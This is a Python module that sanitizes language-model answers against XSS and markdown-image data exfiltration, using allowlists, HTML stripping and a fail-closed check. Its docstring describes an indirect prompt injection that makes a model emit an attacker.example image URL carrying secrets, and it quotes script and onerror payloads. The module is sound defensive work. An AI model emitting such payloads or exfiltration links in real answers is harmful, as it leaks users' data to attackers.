"""Output sanitization (OWASP LLM05 Improper Output Handling, threat model T-33 / C-45).

A model's answer is untrusted input to whatever renders it. Two attacks matter most:

* **Script injection (XSS).** The model is tricked into writing ``<script>`` or
  ``<img src=x onerror=...>``, and a client that renders markdown/HTML runs it.
* **Zero-click data exfiltration.** An indirect prompt injection makes the model
  write ``![](https://attacker.example/p.png?d=<secrets>)``. The client renders the
  image, the browser fetches the URL, and the data is gone, with no click needed.

What this module does to text **outside code blocks**:

1. Removes dangerous elements with their content (``<script>``, ``<iframe>``, ``<svg>`` ...),
   removes every other HTML tag (keeping its text), and escapes any leftover ``<``
   that could start a tag.
2. Removes markdown images unless the host is on the tenant's image allowlist (HTTPS only).
3. Turns markdown links, autolinks, and bare URLs to non-allowlisted hosts into plain
   text. ``javascript:``, ``data:``, ``mailto:`` and relative URLs are never allowed.
4. Re-parses the result with a CommonMark parser (markdown-it) and checks that no
   HTML, off-list image, or off-list link survived. If anything did, the whole
   answer is returned inside a code fence, which renders as plain text (fail closed).

Fenced and indented code blocks are left untouched, since markdown renders them as
text. Clients must still render with a safe markdown renderer or ``textContent``.
This is one layer, not a replacement for a client-side CSP (C-35).
"""

from __future__ import annotations

import html
import re
from collections.abc import Callable, Iterable, Sequence
from dataclasses import dataclass, field
from functools import lru_cache
from urllib.parse import urlsplit

from markdown_it import MarkdownIt
from markdown_it.token import Token

# --- HTML -------------------------------------------------------------------------------
# Elements whose *content* is also dangerous or meaningless as text.
_DANGEROUS_ELEMENTS = (
    "script|style|iframe|frame|frameset|object|embed|applet|svg|math|template|noscript|"
    "noembed|noframes|xmp|textarea|title|form|select|button|video|audio|canvas"
)
_DANGEROUS_OPEN = re.compile(rf"<({_DANGEROUS_ELEMENTS})\b[^<>]{{0,2000}}>", re.IGNORECASE)
_TAG = re.compile(r"</?[A-Za-z][^<>]{0,2000}>|<[!?][^<>]{0,2000}>")
_TAG_START = re.compile(r"<(?=[A-Za-z/!?])")
# Inline code: same-length backtick runs, not across a blank line (CommonMark rules).
_INLINE_CODE = re.compile(r"(?<![\\`])(`+)(?!`)((?:(?!\n[ \t]*\n)[\s\S])+?)(?<!`)\1(?!`)")

# --- Markdown links and images --------------------------------------------------------
_LABEL = r"((?:\\.|[^\[\]\\]|\[(?:\\.|[^\[\]\\])*\]){0,1000})"
_DEST = r"(<[^<>\n]{0,4000}>|[^\s()<>]{0,4000}(?:\([^\s()<>]{0,4000}\)[^\s()<>]{0,4000})*)"
_TITLE = r"(?:\s+(?:\"[^\"]{0,1000}\"|'[^']{0,1000}'|\([^()]{0,1000}\)))?"
_IMAGE = re.compile(rf"!\[{_LABEL}\]\(\s*{_DEST}{_TITLE}\s*\)")
_LINK = re.compile(rf"(?<![!\\])\[{_LABEL}\]\(\s*{_DEST}{_TITLE}\s*\)")
_REF_DEF = re.compile(
    rf"^ {{0,3}}\[{_LABEL}\]:[ \t]*\n?[ \t]*(<[^<>\n]{{0,4000}}>|\S{{1,4000}})[^\n]*$",
    re.MULTILINE,
)
# "](<url>)" and "[r]: <url>" mean the same as without brackets; unwrapping them first
# keeps the autolink and HTML steps from mistaking the URL for a tag.
_ANGLE_DEST = re.compile(r"(\]\(\s*)<([^<>\s()]{1,4000})>")
_ANGLE_DEF = re.compile(r"^( {0,3}\[[^\]\n]{1,1000}\]:[ \t]*)<([^<>\s]{1,4000})>", re.MULTILINE)
_REF_IMAGE = re.compile(rf"!\[{_LABEL}\](?:\[{_LABEL}\])?(?![(:])")
_AUTOLINK = re.compile(r"<([A-Za-z][A-Za-z0-9+.-]{1,31}:[^\s<>]{0,4000})>")
_EMAIL_AUTOLINK = re.compile(r"<([A-Za-z0-9.!#$%&'*+/=?^_`{|}~-]{1,64}@[A-Za-z0-9.-]{1,255})>")
_BARE_URL = re.compile(r"(?i)(?<![\w/@.-])(?:https?://|ftp://|www\.)[^\s<>\"'`\])]{1,4000}")

# Longer answers skip the edits and go straight to the plain-text fallback, which keeps
# worst-case parsing time bounded (the API caps max_tokens at 2048, roughly 8k chars).
MAX_SANITIZE_CHARS = 16_000
IMAGE_REMOVED = "(image removed)"
LINK_REMOVED = "(link removed)"
_HOST_OK = re.compile(r"[a-z0-9](?:[a-z0-9.-]{0,251}[a-z0-9])?")


@dataclass
class SanitizeResult:
    text: str
    html_removed: int = 0
    images_removed: int = 0
    links_removed: int = 0
    fallback: bool = False  # True when the verifier forced plain-text output
    residual: list[str] = field(default_factory=list)  # what the verifier found

    @property
    def changed(self) -> bool:
        return bool(self.html_removed or self.images_removed or self.links_removed)

    def counts(self) -> dict[str, int | bool]:
        return {
            "html_removed": self.html_removed,
            "images_removed": self.images_removed,
            "links_removed": self.links_removed,
            "fallback": self.fallback,
        }


def _host_of(url: str, *, https_only: bool) -> str | None:
    """Return the lowercase host a *browser* would contact, or None if unsafe or unclear.

    Anything ambiguous is refused: backslashes (browsers read them as ``/``, Python does
    not), user-info (``https://trusted.com@evil.com``), percent-encoded or odd hosts.
    """
    url = html.unescape(url).strip()
    if url.startswith("<") and url.endswith(">"):
        url = url[1:-1].strip()
    if not url or any(c.isspace() or ord(c) < 0x20 or c == "\\" for c in url):
        return None
    if url.lower().startswith("www."):
        url = "https://" + url
    if url.startswith("//"):
        url = "https:" + url
    try:
        parts = urlsplit(url)
    except ValueError:
        return None
    allowed_schemes = ("https",) if https_only else ("https", "http")
    if parts.scheme.lower() not in allowed_schemes or not parts.netloc or "@" in parts.netloc:
        return None
    host = (parts.hostname or "").rstrip(".")
    try:
        host = host.encode("idna").decode("ascii").lower()
    except UnicodeError:
        return None
    return host if _HOST_OK.fullmatch(host) else None


def is_allowed(url: str, allowlist: Sequence[str], *, https_only: bool = False) -> bool:
    if not allowlist:
        return False
    host = _host_of(url, https_only=https_only)
    if host is None:
        return False
    return any(host == d or host.endswith("." + d) for d in allowlist)


def _label_key(label: str) -> str:
    return " ".join(label.lower().split())


@lru_cache
def _md() -> MarkdownIt:
    return MarkdownIt("commonmark", {"html": True})


def _code_lines(text: str) -> set[int]:
    """Line numbers inside fenced or indented code blocks, per CommonMark."""
    lines: set[int] = set()
    for tok in _md().parse(text):
        if tok.type in ("fence", "code_block") and tok.map:
            lines.update(range(tok.map[0], tok.map[1]))
    return lines


def _segments(text: str) -> list[tuple[bool, str]]:
    """Split into (is_code, chunk) pieces, keeping line endings."""
    code = _code_lines(text)
    out: list[tuple[bool, str]] = []
    for i, line in enumerate(text.splitlines(keepends=True)):
        is_code = i in code
        if out and out[-1][0] == is_code:
            out[-1] = (is_code, out[-1][1] + line)
        else:
            out.append((is_code, line))
    return out


def _outside_inline_code(text: str, fn: Callable[[str], str]) -> str:
    """Apply ``fn`` to text outside inline code spans."""
    out, pos = [], 0
    for m in _INLINE_CODE.finditer(text):
        out.append(fn(text[pos : m.start()]))
        out.append(m.group(0))
        pos = m.end()
    out.append(fn(text[pos:]))
    return "".join(out)


def _kept_spans(text: str) -> list[tuple[int, int]]:
    """Sorted, non-overlapping spans of markdown images, links, and reference definitions."""
    spans = sorted(
        (m.start(), m.end()) for rx in (_IMAGE, _LINK, _REF_DEF) for m in rx.finditer(text)
    )
    merged: list[tuple[int, int]] = []
    for s, e in spans:
        if merged and s < merged[-1][1]:
            merged[-1] = (merged[-1][0], max(e, merged[-1][1]))
        else:
            merged.append((s, e))
    return merged


class OutputSanitizer:
    def __init__(self, image_allowlist: Iterable[str] = (), link_allowlist: Iterable[str] = ()):
        self.images = tuple(d.lower() for d in image_allowlist)
        self.links = tuple(d.lower() for d in link_allowlist)

    def _img_ok(self, url: str) -> bool:
        return is_allowed(url, self.images, https_only=True)

    def _link_ok(self, url: str) -> bool:
        return is_allowed(url, self.links)

    # -- step 1: HTML ------------------------------------------------------------------
    @staticmethod
    def _drop_blocks(text: str) -> tuple[str, int]:
        """Remove comments and dangerous elements *with* their content, in linear time.

        A lazy regex like ``<script>.*?</script>`` rescans to the end of the text for
        every unclosed opener (quadratic). Here a failed search for a closer is
        remembered, because a later opener can't find one either.
        """
        out: list[str] = []
        pos = removed = 0
        no_closer: set[str] = set()
        low = text.lower()
        while True:
            c = low.find("<!--", pos)
            m = _DANGEROUS_OPEN.search(text, pos)
            if c == -1 and m is None:
                break
            if c != -1 and (m is None or c < m.start()):
                end = low.find("-->", c + 4)
                if end == -1:
                    break  # unclosed comment: the "<" gets escaped later
                out.append(text[pos:c])
                pos, removed = end + 3, removed + 1
                continue
            if m is None:  # unreachable; narrows the type for mypy
                break
            name = m.group(1).lower()
            close = -1 if name in no_closer else low.find("</" + name, m.end())
            if close == -1:
                no_closer.add(name)
                out.append(text[pos : m.start()])  # drop just the opener
                pos, removed = m.end(), removed + 1
                continue
            gt = low.find(">", close)
            out.append(text[pos : m.start()])
            pos, removed = (len(text) if gt == -1 else gt + 1), removed + 1
        out.append(text[pos:])
        return "".join(out), removed

    def _strip_html(self, text: str, res: SanitizeResult) -> str:
        for _ in range(10):  # loop: "<scr<b>ipt>" becomes "<script>" after one pass
            before = text
            text, n1 = self._drop_blocks(text)
            text, n2 = _TAG.subn("", text)
            res.html_removed += n1 + n2
            if text == before:
                break
        text, n = _TAG_START.subn("&lt;", text)  # unclosed "<img src=x onerror=..."
        res.html_removed += n
        return text

    # -- steps 2-3: images and links ---------------------------------------------------
    def _prose(self, text: str, res: SanitizeResult, defs: dict[str, str]) -> str:
        text = _ANGLE_DEF.sub(r"\1\2", _ANGLE_DEST.sub(r"\1\2", text))

        def autolink(m: re.Match[str]) -> str:
            url = m.group(1)
            if self._link_ok(url):
                return f"[{url}]({url})"
            res.links_removed += 1
            return LINK_REMOVED

        text = _AUTOLINK.sub(autolink, text)
        text = _EMAIL_AUTOLINK.sub(r"\1", text)  # keep the address as plain text
        text = _outside_inline_code(text, lambda t: self._strip_html(t, res))

        def ref_def(m: re.Match[str]) -> str:
            url = m.group(2)
            if self._link_ok(url) or self._img_ok(url):
                return m.group(0)
            res.links_removed += 1
            return ""

        text = _REF_DEF.sub(ref_def, text)

        def image(m: re.Match[str]) -> str:
            if self._img_ok(m.group(2)):
                return m.group(0)
            res.images_removed += 1
            return IMAGE_REMOVED

        def ref_image(m: re.Match[str]) -> str:
            key = _label_key(m.group(2) or m.group(1))
            if key not in defs:
                return m.group(0)  # not a reference image, just text
            if self._img_ok(defs[key]):
                return m.group(0)
            res.images_removed += 1
            return IMAGE_REMOVED

        def link(m: re.Match[str]) -> str:
            if self._link_ok(m.group(2)):
                return m.group(0)
            res.links_removed += 1
            return f"{m.group(1)} {LINK_REMOVED}".strip()

        def bare(m: re.Match[str]) -> str:
            url = m.group(0).rstrip(".,;:!?")
            if self._link_ok(url):
                return m.group(0)
            res.links_removed += 1
            return LINK_REMOVED + m.group(0)[len(url) :]

        text = _IMAGE.sub(image, text)
        text = _REF_IMAGE.sub(ref_image, text)
        text = _LINK.sub(link, text)
        # Bare URLs, outside the links, images, and definitions we decided to keep.
        out, pos = [], 0
        for start, end in _kept_spans(text):
            out.append(_BARE_URL.sub(bare, text[pos:start]))
            out.append(text[start:end])
            pos = end
        out.append(_BARE_URL.sub(bare, text[pos:]))
        return "".join(out)

    # -- step 4: independent verification ----------------------------------------------
    def residual(self, text: str) -> list[str]:
        """What a CommonMark renderer would still produce that we don't allow."""
        found: list[str] = []

        def walk(tokens: list[Token]) -> None:
            for t in tokens:
                if t.type in ("html_block", "html_inline"):
                    found.append("html")
                elif t.type == "image" and not self._img_ok(str(t.attrs.get("src", ""))):
                    found.append("image")
                elif t.type == "link_open" and not self._link_ok(str(t.attrs.get("href", ""))):
                    found.append("link")
                if t.children:
                    walk(t.children)

        tokens = _md().parse(text)
        walk(tokens)
        code_lines = {
            i
            for t in tokens
            if t.type in ("fence", "code_block") and t.map
            for i in range(t.map[0], t.map[1])
        }
        skip = _kept_spans(text) + [(c.start(), c.end()) for c in _INLINE_CODE.finditer(text)]
        for m in _BARE_URL.finditer(text):  # GFM-style autolinks in other renderers
            if any(s <= m.start() < e for s, e in skip):
                continue
            if text.count("\n", 0, m.start()) in code_lines:
                continue
            if not self._link_ok(m.group(0).rstrip(".,;:!?")):
                found.append("bare_url")
        return found

    def sanitize(self, text: str) -> SanitizeResult:
        res = SanitizeResult(text)
        if len(text) > MAX_SANITIZE_CHARS:
            res.residual, res.fallback = ["too_long"], True
            res.text = _as_plain_text(text)
            return res
        defs = {_label_key(m.group(1)): m.group(2) for m in _REF_DEF.finditer(text)}
        out = "".join(
            chunk if is_code else self._prose(chunk, res, defs)
            for is_code, chunk in _segments(text)
        )
        leftover = self.residual(out)
        if leftover:
            # Our edits and a real parser disagree. Fail closed: render as plain text.
            res.residual = leftover
            res.fallback = True
            out = _as_plain_text(out)
        res.text = out
        return res


def _as_plain_text(text: str) -> str:
    """Wrap in a tilde fence longer than any tilde run inside, so it can't be closed early."""
    fence = "~" * max(3, 1 + max((len(r) for r in re.findall(r"~+", text)), default=0))
    return f"{fence}text\n{text}\n{fence}"


def sanitize_output(
    text: str, image_allowlist: Iterable[str] = (), link_allowlist: Iterable[str] = ()
) -> SanitizeResult:
    return OutputSanitizer(image_allowlist, link_allowlist).sanitize(text)
